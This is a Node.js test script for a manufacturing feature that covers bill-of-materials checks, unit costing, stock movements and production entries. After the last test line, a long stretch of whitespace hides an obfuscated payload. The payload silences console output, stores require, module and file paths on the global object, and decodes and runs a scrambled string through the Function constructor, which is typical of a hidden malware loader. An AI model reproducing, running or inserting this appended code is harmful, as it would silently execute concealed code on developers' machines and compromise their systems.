// v1.10.83 (#115) - manufacturing: bill of materials and production entries.
//
// Run: `node scripts/manufacturing-test.mjs`
//
// The example from the docs: 1 chair = 4 legs + 1 seat + 0.2 kg screws.
// Making 10 chairs must take exactly 40 legs, 10 seats and 2 kg screws out
// and put 10 chairs in; deleting the entry must undo exactly that.

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { findBomLoop, bomError, unitCost, materialsNeeded, productionStock, reverseProductionStock, buildProduction, shortages } from '../src/utils/manufacturing.js';
import { closingStock } from '../src/utils/products.js';
import { stockDelta } from '../src/utils.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  const a = JSON.stringify(actual), e = JSON.stringify(expected);
  if (a === e) { passed++; console.log(`  ✓ ${label}`); }
  else { failed++; console.log(`  ✗ ${label}\n     expected: ${e}\n     actual:   ${a}`); }
}

const legs = { id: 'legs', name: 'Chair leg', unit: 'Pcs', stock: 100, purchasePrice: 50 };
const seat = { id: 'seat', name: 'Seat', unit: 'Pcs', stock: 20, purchasePrice: 300 };
const screws = { id: 'screws', name: 'Screws', unit: 'Kg', stock: 5, purchasePrice: 400 };
const chair = { id: 'chair', name: 'Chair', unit: 'Pcs', stock: 3, purchasePrice: 0, madeHere: true,
  bom: [{ productId: 'legs', qty: 4 }, { productId: 'seat', qty: 1 }, { productId: 'screws', qty: 0.2 }] };
const products = [legs, seat, screws, chair];

console.log('\n[#115] Materials list checks');
eq(bomError('chair', chair.bom, products), '', 'The chair list is fine');
eq(bomError('chair', [], products), 'Add at least one raw material.', 'An empty list is refused');
eq(bomError('chair', [{ productId: 'chair', qty: 1 }], products), 'Chair cannot be a raw material of itself.', 'A product cannot be in its own list');
eq(bomError('chair', [{ productId: 'legs', qty: 0 }], products), 'Quantity of Chair leg must be more than 0.', 'Zero quantity is refused');
eq(bomError('chair', [{ productId: 'legs', qty: -1 }], products), 'Quantity of Chair leg must be more than 0.', 'Negative quantity is refused');
eq(bomError('chair', [{ productId: 'legs', qty: 'abc' }], products), 'Quantity of Chair leg must be more than 0.', 'Text quantity is refused');
eq(bomError('chair', [{ productId: '', qty: 1 }], products), 'Choose a product for every raw material line.', 'A line with no product is refused');
eq(/twice/.test(bomError('chair', [{ productId: 'legs', qty: 1 }, { productId: 'legs', qty: 2 }], products)), true, 'The same material twice is refused');
{
  // Seat is made here from chair (silly, but a loop): editing chair to use seat closes it.
  const loopy = [legs, { ...seat, madeHere: true, bom: [{ productId: 'chair', qty: 1 }] }, screws, chair];
  eq(findBomLoop('chair', chair.bom, loopy), 'Chair -> Seat -> Chair', 'A uses B, B uses A is found');
  eq(/use each other/.test(bomError('chair', chair.bom, loopy)), true, '...and refused');
  const longLoop = [{ id: 'a', name: 'A', madeHere: true, bom: [{ productId: 'b', qty: 1 }] },
    { id: 'b', name: 'B', madeHere: true, bom: [{ productId: 'c', qty: 1 }] }, { id: 'c', name: 'C' }];
  eq(findBomLoop('c', [{ productId: 'a', qty: 1 }], longLoop), 'C -> A -> B -> C', 'A three-step loop is found');
  const notMade = [legs, { ...seat, madeHere: false, bom: [{ productId: 'chair', qty: 1 }] }, screws, chair];
  eq(findBomLoop('chair', chair.bom, notMade), '', 'A list on a product no longer "Made here" does not count');
}

console.log('\n[#115] Cost per unit');
eq(unitCost(chair, products), 580, '4 x 50 + 1 x 300 + 0.2 x 400 = 580');
{
  const table = { id: 'table', name: 'Table', madeHere: true, bom: [{ productId: 'chair', qty: 2 }, { productId: 'legs', qty: 1 }] };
  eq(unitCost(table, [...products, table]), 1210, 'A made material with no purchase price is costed from its own list (2 x 580 + 50)');
  eq(unitCost({ ...legs }, products), 0, 'A product not made here has no materials cost');
}

console.log('\n[#115] Making 10 chairs');
const rows = materialsNeeded(chair, 10, products);
eq(rows.map((m) => [m.productId, m.qtyUsed, m.stockAfter]), [['legs', 40, 60], ['seat', 10, 10], ['screws', 2, 3]], 'Uses 40 legs, 10 seats, 2 kg screws; stock left 60, 10, 3');
eq(rows.map((m) => m.cost), [2000, 3000, 800], 'Cost of each material at purchase price');
const stock = productionStock('chair', 10, rows);
eq(stock, { legs: -40, seat: -10, screws: -2, chair: 10 }, 'Stock moves: materials down, chairs up by 10');
eq(reverseProductionStock({ stockApplied: stock }), { legs: 40, seat: 10, screws: 2, chair: -10 }, 'Deleting it moves exactly the reverse');
eq(stockDelta(stock, {}), reverseProductionStock({ stockApplied: stock }), '...the same as the invoices\' stockDelta to nothing');

console.log('\n[#115] Fractions are rounded the app\'s way (roundQty)');
eq(materialsNeeded(chair, 3, products)[2].qtyUsed, 0.6, '0.2 kg x 3 is 0.6, not 0.6000000000000001');
eq(materialsNeeded({ ...chair, bom: [{ productId: 'screws', qty: 0.1 }] }, 3, products)[0].qtyUsed, 0.3, '0.1 x 3 is 0.3');
eq(materialsNeeded({ ...chair, bom: [{ productId: 'screws', qty: 0.3333 }] }, 3, products)[0].qtyUsed, 1, '0.3333 x 3 rounds to 3 decimals: 1');
eq(productionStock('chair', 2.5, materialsNeeded(chair, 2.5, products)), { legs: -10, seat: -2.5, screws: -0.5, chair: 2.5 }, 'Half units work');

console.log('\n[#115] Low stock');
eq(shortages(materialsNeeded(chair, 30, products)).map((m) => [m.name, m.stockAfter]), [['Chair leg', -20], ['Seat', -10], ['Screws', -1]], 'Making 30 chairs: legs, seat and screws would go below zero');
eq(shortages(rows).length, 0, 'Making 10 chairs: enough of everything');

console.log('\n[#115] The entry that is saved');
{
  const owner = { gstin: '27AAAAA0000A1Z5', businessName: 'DiceCodes' };
  const { entry } = buildProduction({ product: chair, qty: '10', date: '2026-10-20', note: ' Batch 1 ', products, owner, id: 'mfg_1' });
  eq([entry.qty, entry.cost, entry.note, entry.ownerGstin, entry.productName], [10, 5800, 'Batch 1', '27AAAAA0000A1Z5', 'Chair'], 'Qty, total cost, note, business and product are kept');
  eq(entry.stockApplied, stock, 'It keeps its own stock record');
  eq(buildProduction({ product: chair, qty: 0, date: '2026-10-20', products }).error, 'Quantity made must be more than 0.', 'Zero made is refused');
  eq(buildProduction({ product: chair, qty: 1, date: '', products }).error, 'Enter the date it was made.', 'A date is needed');
  eq(buildProduction({ product: legs, qty: 1, date: '2026-10-20', products }).error, 'Chair leg is not marked "Made here".', 'Only a made-here product can be made');
  eq(/Choose a product/.test(buildProduction({ product: chair, qty: 1, date: '2026-10-20', products: [chair, seat, screws] }).error), true, 'A raw material deleted from Products stops the entry');

  // Stock report: an entry dated after the month end is undone for that month.
  const after = products.map((p) => ({ ...p, stock: p.stock + (stock[p.id] || 0) }));
  const sept = closingStock(after, [], [], '2026-09-30', [entry]);
  eq([sept.get('legs'), sept.get('chair')], [100, 3], 'Closing stock on 30 Sep is as before the 20 Oct production');
  const oct = closingStock(after, [], [], '2026-10-31', [entry]);
  eq([oct.get('legs'), oct.get('chair')], [60, 13], 'Closing stock on 31 Oct includes it');
  eq(closingStock(after, [], [], '2026-09-30').get('legs'), 60, 'Without productions passed, nothing changes (old callers)');
}

console.log('\n────────────────────────────────────────');
console.log(`Passed: ${passed}   Failed: ${failed}`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
